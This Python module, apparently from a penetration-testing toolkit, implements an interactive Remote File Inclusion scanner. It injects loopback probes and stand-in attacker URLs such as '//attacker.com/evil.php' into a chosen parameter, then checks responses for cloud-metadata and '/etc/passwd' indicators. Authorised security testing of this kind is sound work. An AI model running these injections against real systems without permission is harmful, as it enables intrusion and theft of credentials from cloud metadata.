from __future__ import annotations

from .banner import show_banner
from .colour_design_system import C, SEP, color, pause, _err, _info, _ok, _warn
from .http_engine import _get, _post, _session
from .input_helpers import _ask
from .optional_deps import HAVE_REQ
from .path_library import RFI_TEST_URLS


def action_rfi():
    show_banner()
    print(color("  ┌─ RFI — REMOTE FILE INCLUSION", C.YELLOW + C.BOLD))
    print()
    _info("Tests if the parameter accepts remote URLs.")
    _info("Injects known endpoints (AWS metadata, etc.)")
    _info("and checks for URL reflection in response.")
    print()

    if not HAVE_REQ:
        _err("pip install requests"); pause(); return

    url   = _ask("Target URL", "http://target.com/page.php?file=x")
    param = _ask("Parameter", "file")
    print()
    print(f"  {color('[1]', C.GREEN)} GET  "
          f"  {color('[2]', C.GREEN)} POST")
    method = {"1": "GET", "2": "POST"}.get(_ask("Method", "1"), "GET")

    # Custom remote URL option
    custom = _ask(
        "Custom remote URL to inject "
        "(Enter=use built-in list)", "")
    if custom:
        rfi_targets = [(custom, "Custom URL")]
    else:
        rfi_targets = [(u, u[:55]) for u in RFI_TEST_URLS]
        # Also inject raw http:// probes
        extra = [
            "http://127.0.0.1/",
            "http://localhost/",
            "https://example.com/",
            "http://0.0.0.0/",
            "http://[::1]/",
            "\\\\attacker.com\\share\\evil.php",
            "//attacker.com/evil.php",
        ]
        rfi_targets += [(u, u) for u in extra]

    session  = _session()
    inject   = _get if method == "GET" else _post
    findings = []

    print()
    print(color("  ┌─ TESTING RFI", C.YELLOW + C.BOLD))
    print()

    rfi_kws = [
        "ami-id", "instance-id",
        "meta-data", "computeMetadata",
        "169.254.169.254",
        "localhost", "127.0.0.1",
        "root:x:", "Warning:", "Fatal error",
    ]

    for rfi_url, desc in rfi_targets:
        resp = inject(session, url, param, rfi_url)
        if resp is None:
            print(f"  {color('[ ]', C.DIM)}"
                  f"  {color(desc[:55], C.DIM)}"
                  f"  {color('no response', C.DIM)}")
            continue

        hit = ""
        for kw in rfi_kws:
            if kw.lower() in resp.text.lower():
                hit = kw
                break

        # Check if the URL itself is reflected
        if not hit and rfi_url in resp.text:
            hit = "(URL reflected)"

        if hit:
            findings.append((rfi_url, desc, hit))
            print(
                f"  {color('[VULN]', C.RED + C.BOLD)}"
                f"  {color(desc[:50], C.YELLOW)}")
            print(
                f"    {color('keyword', C.DIM)}"
                f"  {color(hit, C.GREEN)}")
            idx = resp.text.lower().find(hit.lower())
            if idx != -1:
                snip = resp.text[
                    max(0, idx - 20):idx + 100].strip()
                print(
                    f"    {color('▸', C.DIM)}"
                    f"  {color(snip[:70], C.DIM)}")
        else:
            status_s = color(
                str(resp.status_code),
                C.GREEN if resp.status_code == 200 else C.DIM)
            print(
                f"  {color('[ ]', C.DIM)}"
                f"  {color(desc[:50], C.DIM)}"
                f"  HTTP {status_s}")

    print(); print(SEP)
    if findings:
        _warn(f"{len(findings)} potential RFI vector(s) found.")
        _warn("Confirm manually — may be false positive.")
    else:
        _ok("No RFI indicators detected.")
    print(SEP)
    pause()
